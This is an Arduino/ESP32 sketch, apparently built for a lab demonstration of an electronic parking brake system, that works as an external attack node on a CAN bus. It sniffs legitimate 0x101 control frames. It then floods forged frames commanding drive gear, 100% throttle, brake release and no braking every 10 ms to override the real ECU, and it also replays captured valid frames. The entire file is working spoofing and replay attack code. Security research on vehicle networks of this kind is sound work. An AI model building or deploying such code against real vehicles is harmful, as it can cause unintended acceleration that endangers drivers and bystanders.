// ============================================================================
// 專案：Smart-EPB 純外部攻擊節點 (ECU #3 - 連續覆蓋壓制版)
// 原檔名：SmartEPB_ECU3_v2
// 觸發方式：
//   - 序列埠輸入 '1' / 按板載 BOOT(GPIO 0) / P27 碰 GND -> 連續 2 秒每 10ms 狂灌假冒 0x101 (100%油門, 假簽章 DEAD)
//   - 序列埠輸入 '2' / P26 碰 GND                    -> 重放側錄到的合法舊 0x101 (真簽章 + 過期舊序號)
// ============================================================================

#include <Arduino.h>
#include <SPI.h>
#include <mcp_can.h>
#include <stdint.h>
#include <stdbool.h>
#include <string.h>

#define CAN_CS_PIN      5
#define CAN_INT_PIN     4
#define BTN_BOOT_PIN    0     // 板載 BOOT 鍵 (通電後才可按)
#define BTN_SPOOF_PIN   27    // 外接按鈕/杜邦線碰 GND -> 連續假冒 0x101 (2秒)
#define BTN_REPLAY_PIN  26    // 外接按鈕/杜邦線碰 GND -> 重放舊 0x101
#define LED_STATUS_PIN  2

MCP_CAN CAN0(CAN_CS_PIN);

uint16_t latestBusSeq   = 11;
uint8_t  savedFrame[8]  = {0};
bool     hasSavedFrame  = false;
uint32_t lastSaveMs     = 0;

uint32_t sniffed0x101   = 0;
uint32_t txAtkCnt       = 0;

// 連續壓制發射狀態
bool     spoofBurstOn   = false;
uint32_t spoofBurstEnd  = 0;
uint32_t lastSpoofTxMs  = 0;

void fireSpoof0x101Once(void) {
  uint16_t fakeSeq = latestBusSeq + 5;
  uint8_t fakeData[8] = {
    0x01,                       // D 檔
    100,                        // 假冒 100% 油門暴衝！
    0x00,                       // EPB 釋放
    0x00,                       // 無煞車
    (uint8_t)(fakeSeq >> 8),
    (uint8_t)(fakeSeq & 0xFF),
    0xDE, 0xAD                  // 沒有 SHARED_KEY，只能填假簽章
  };
  if (CAN0.sendMsgBuf(0x101, 0, 8, fakeData) == CAN_OK) {
    txAtkCnt++;
    digitalWrite(LED_STATUS_PIN, !digitalRead(LED_STATUS_PIN));
  }
}

void fireReplay0x101(void) {
  if (!hasSavedFrame) {
    Serial.println("[ECU#3-WARN] 尚未錄到行駛中的 0x101，請先按網頁『① 正常起步巡航』等 3 秒！");
    return;
  }
  uint16_t oldSeq = ((uint16_t)savedFrame[4] << 8) | savedFrame[5];
  if (CAN0.sendMsgBuf(0x101, 0, 8, savedFrame) == CAN_OK) {
    txAtkCnt++;
    digitalWrite(LED_STATUS_PIN, !digitalRead(LED_STATUS_PIN));
    Serial.printf("[ECU#3-ATK] 重放合法舊 0x101！Thr=%u%% 舊Seq=%u (目前=%u) Tag=%02X%02X\n",
                  savedFrame[1], oldSeq, latestBusSeq, savedFrame[6], savedFrame[7]);
  }
}

void setup() {
  pinMode(LED_STATUS_PIN, OUTPUT);
  pinMode(BTN_BOOT_PIN, INPUT_PULLUP);
  pinMode(BTN_SPOOF_PIN, INPUT_PULLUP);
  pinMode(BTN_REPLAY_PIN, INPUT_PULLUP);
  pinMode(CAN_INT_PIN, INPUT);
  Serial.begin(115200);

  if (CAN0.begin(MCP_ANY, CAN_500KBPS, MCP_8MHZ) == CAN_OK) {
    CAN0.setMode(MCP_NORMAL);
    Serial.println("[ECU#3-HW] 外部攻擊節點啟動成功 (連續覆蓋壓制版, 500 kbps)");
    Serial.println("[ECU#3-HELP] '1'/BOOT/P27 = 連續 2 秒假冒 0x101 (100%油門) | '2'/P26 = 重放舊 0x101");
  } else {
    Serial.println("[ECU#3-ERR] MCP2515 初始化失敗，請檢查 SPI 接線與 5V 供電！");
  }
}

void loop() {
  static uint32_t lastBtnMs = 0, lastLogMs = 0;
  uint32_t now = millis();

  // 1. 被動側錄合法 0x101
  while (CAN0.checkReceive() == CAN_MSGAVAIL) {
    unsigned long rxId = 0;
    byte len = 0;
    byte rxData[8] = {0};
    CAN0.readMsgBuf(&rxId, &len, rxData);
    rxId &= 0x7FFUL;

    if (rxId == 0x101 && len >= 8) {
      sniffed0x101++;
      latestBusSeq = ((uint16_t)rxData[4] << 8) | rxData[5];

      if (hasSavedFrame) {
        uint16_t oldSeq = ((uint16_t)savedFrame[4] << 8) | savedFrame[5];
        if ((int16_t)(latestBusSeq - oldSeq) < 0) hasSavedFrame = false;
      }
      if (rxData[0] == 1 && rxData[1] > 0) {
        if (!hasSavedFrame || (now - lastSaveMs >= 2000U)) {
          memcpy(savedFrame, rxData, 8);
          hasSavedFrame = true;
          lastSaveMs = now;
        }
      }
    }
  }

  // 2. 實體按鍵觸發
  if (now - lastBtnMs >= 500U) {
    if (digitalRead(BTN_BOOT_PIN) == LOW || digitalRead(BTN_SPOOF_PIN) == LOW) {
      lastBtnMs = now;
      spoofBurstOn  = true;
      spoofBurstEnd = now + 2000U;
      Serial.println("[ECU#3-BURST] 開始連續 2 秒 (每 10ms) 注入假冒 0x101 (100%油門, 假簽章 DEAD)！");
    } else if (digitalRead(BTN_REPLAY_PIN) == LOW) {
      lastBtnMs = now;
      fireReplay0x101();
    }
  }

  // 3. 序列埠輸入 ('1' / '2')
  while (Serial.available()) {
    char cmd = (char)Serial.read();
    if (cmd == '1') {
      spoofBurstOn  = true;
      spoofBurstEnd = now + 2000U;
      Serial.println("[ECU#3-BURST] 開始連續 2 秒 (每 10ms) 注入假冒 0x101 (100%油門, 假簽章 DEAD)！");
    } else if (cmd == '2') {
      fireReplay0x101();
    }
  }

  // 4. 執行 2 秒連續覆蓋發射 (壓過 ECU #1 每 20ms 一次的正常幀)
  if (spoofBurstOn) {
    if (now >= spoofBurstEnd) {
      spoofBurstOn = false;
      Serial.println("[ECU#3-BURST] 連續假冒 0x101 攻擊結束。");
    } else if (now - lastSpoofTxMs >= 10U) {
      lastSpoofTxMs = now;
      fireSpoof0x101Once();
    }
  }

  // 5. 每秒印出側錄狀態
  if (now - lastLogMs >= 1000U) {
    lastLogMs = now;
    uint16_t oldSeq = hasSavedFrame ? (((uint16_t)savedFrame[4] << 8) | savedFrame[5]) : 0;
    Serial.printf("[ECU#3-SNIFF] 側錄 0x101=%lu 筆 | latestSeq=%u | 重放快照=%s(Seq=%u) | 已發射=%lu\n",
                  (unsigned long)sniffed0x101, latestBusSeq,
                  hasSavedFrame ? "YES" : "NO", oldSeq, (unsigned long)txAtkCnt);
  }
}
